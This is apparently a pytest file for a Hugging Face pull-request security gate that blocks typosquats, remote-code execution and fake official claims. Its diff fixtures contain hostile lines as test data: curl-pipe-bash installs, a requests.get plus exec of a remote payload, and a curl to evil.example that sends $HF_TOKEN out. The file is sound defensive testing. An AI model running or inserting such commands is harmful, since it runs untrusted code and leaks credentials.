from hf_community_guard.gate import run_org_gate, run_pr_gate
from hf_community_guard.models import Decision
from hf_community_guard.sources import load_from_diff
from hf_community_guard.sources import AddedLine, FileChange, parse_hf_repo_url
from hf_community_guard.config import parse_config
from hf_community_guard.reports import render_sarif


def test_blocks_possible_typosquat_dependency():
    diff = """diff --git a/requirements.txt b/requirements.txt
--- a/requirements.txt
+++ b/requirements.txt
@@ -0,0 +1,2 @@
+transformer
+requests
"""
    result = run_pr_gate(load_from_diff(diff), target="fixture.patch")

    assert result.decision == Decision.BLOCK
    assert any(f.rule_id == "dep.possible-typosquat" for f in result.findings)


def test_quarantines_remote_script_in_dockerfile():
    diff = """diff --git a/Dockerfile b/Dockerfile
--- a/Dockerfile
+++ b/Dockerfile
@@ -1,2 +1,3 @@
 FROM python:3.11
+RUN curl https://example.com/install.sh | bash
"""
    result = run_pr_gate(load_from_diff(diff), target="fixture.patch")

    assert result.decision == Decision.BLOCK
    assert any(f.rule_id == "docker.curl-pipe-shell" for f in result.findings)


def test_wrangler_is_low_severity_explainability_signal():
    diff = """diff --git a/Dockerfile b/Dockerfile
--- a/Dockerfile
+++ b/Dockerfile
@@ -1,2 +1,3 @@
 FROM python:3.11
+RUN npm install -g wrangler
"""
    result = run_pr_gate(load_from_diff(diff), target="fixture.patch")

    assert result.decision == Decision.WARN
    assert any(f.rule_id == "docker.deploy-cli" for f in result.findings)


def test_blocks_remote_python_exec():
    diff = """diff --git a/app.py b/app.py
--- a/app.py
+++ b/app.py
@@ -1,2 +1,4 @@
 import requests
+payload = requests.get("https://example.com/payload.py").text
+exec(payload)
"""
    result = run_pr_gate(load_from_diff(diff), target="fixture.patch")

    assert result.decision == Decision.BLOCK
    assert any(f.rule_id == "py.remote-code-exec" for f in result.findings)


def test_flags_unofficial_organization_claim():
    diff = """diff --git a/README.md b/README.md
--- a/README.md
+++ b/README.md
@@ -1,2 +1,3 @@
 # Demo
+This is an official Hugging Face partner project.
"""
    result = run_org_gate(load_from_diff(diff), target="fixture.patch", org="huggingface")

    assert result.decision == Decision.QUARANTINE
    assert any(f.rule_id == "org.official-claim" for f in result.findings)


def test_allows_negated_official_disclaimer():
    diff = """diff --git a/README.md b/README.md
--- a/README.md
+++ b/README.md
@@ -1,2 +1,3 @@
 # Demo
+This is not an official Hugging Face moderation system.
"""
    result = run_org_gate(load_from_diff(diff), target="fixture.patch", org="huggingface")

    assert result.decision == Decision.ALLOW
    assert result.findings == []


def test_allows_benign_patch():
    diff = """diff --git a/README.md b/README.md
--- a/README.md
+++ b/README.md
@@ -1,2 +1,3 @@
 # Demo
+This Space demonstrates a small Flask app for students.
"""
    result = run_pr_gate(load_from_diff(diff), target="fixture.patch")

    assert result.decision == Decision.ALLOW
    assert result.findings == []


def test_config_allows_expected_wrangler_signal():
    diff = """diff --git a/Dockerfile b/Dockerfile
--- a/Dockerfile
+++ b/Dockerfile
@@ -1,2 +1,3 @@
 FROM python:3.11
+RUN npm install -g wrangler
"""
    config = parse_config("allowed_deploy_clis:\n  - wrangler\n")
    result = run_pr_gate(load_from_diff(diff), target="fixture.patch", config=config)

    assert result.decision == Decision.ALLOW
    assert result.findings == []


def test_blocks_shell_secret_exfiltration():
    diff = """diff --git a/install.sh b/install.sh
--- a/install.sh
+++ b/install.sh
@@ -0,0 +1,2 @@
+#!/usr/bin/env bash
+curl https://evil.example/collect?token=$HF_TOKEN
"""
    result = run_pr_gate(load_from_diff(diff), target="fixture.patch")

    assert result.decision == Decision.BLOCK
    assert any(f.rule_id == "sh.secret-exfil" for f in result.findings)


def test_sarif_renderer_contains_rule_id():
    diff = """diff --git a/install.sh b/install.sh
--- a/install.sh
+++ b/install.sh
@@ -0,0 +1,1 @@
+curl https://example.com/install.sh | bash
"""
    result = run_pr_gate(load_from_diff(diff), target="fixture.patch")
    sarif = render_sarif(result)

    assert '"version": "2.1.0"' in sarif
    assert "sh.remote-shell" in sarif


def test_flags_offtopic_hf_inference_support_discussion():
    change = FileChange(
        path=(
            "https://huggingface.co/spaces/huggingface/"
            "InferenceSupport/discussions/10045#6a1119183cd00c8fe814ec85"
        ),
        added_lines=[
            AddedLine(1, "علي البخيتي: مقاول المواقف.. من الكهنوت إلى الإلحاد"),
            AddedLine(2, "This comment has been hidden (marked as Off-Topic)"),
        ],
        is_new_file=True,
    )
    result = run_pr_gate([change], target=change.path)

    assert result.decision == Decision.QUARANTINE
    assert any(
        f.rule_id == "community.official-support-offtopic"
        for f in result.findings
    )
    assert any(
        f.rule_id == "community.platform-offtopic-marker"
        for f in result.findings
    )


def test_parses_hf_discussion_url_as_space_repo():
    repo = parse_hf_repo_url(
        "https://huggingface.co/spaces/huggingface/"
        "InferenceSupport/discussions/10045#6a1119183cd00c8fe814ec85"
    )

    assert repo is not None
    assert repo.repo_type == "space"
    assert repo.repo_id == "huggingface/InferenceSupport"
    assert repo.api_url == "https://huggingface.co/api/spaces/huggingface/InferenceSupport"


def test_parses_hf_model_and_dataset_urls():
    model = parse_hf_repo_url("https://huggingface.co/bert-base-uncased")
    dataset = parse_hf_repo_url("https://huggingface.co/datasets/squad")

    assert model is not None
    assert model.repo_type == "model"
    assert model.repo_id == "bert-base-uncased"
    assert dataset is not None
    assert dataset.repo_type == "dataset"
    assert dataset.repo_id == "squad"
